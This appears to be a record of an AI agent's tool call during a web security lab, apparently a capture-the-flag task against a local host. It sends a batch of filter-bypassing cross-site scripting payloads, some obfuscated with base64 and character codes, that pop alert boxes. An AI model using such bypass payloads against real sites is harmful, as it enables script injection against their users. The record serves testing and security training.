# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-body-size":4096,"method":"GET","query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32811/page","variables":{"payload":["\u003cimg src=x onerror=eval(atob('YWxlcnQoJ1hTUycp'))\u003e\u003e","\u003cscript\u003eeval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))\u003c/script\u003e","\u003cimg src=x onerror=confirm('XSS')\u003e","\u003csvg onload=prompt('XSS')\u003e"]}},"identifier":"test_waf_bypass_batch"}
```

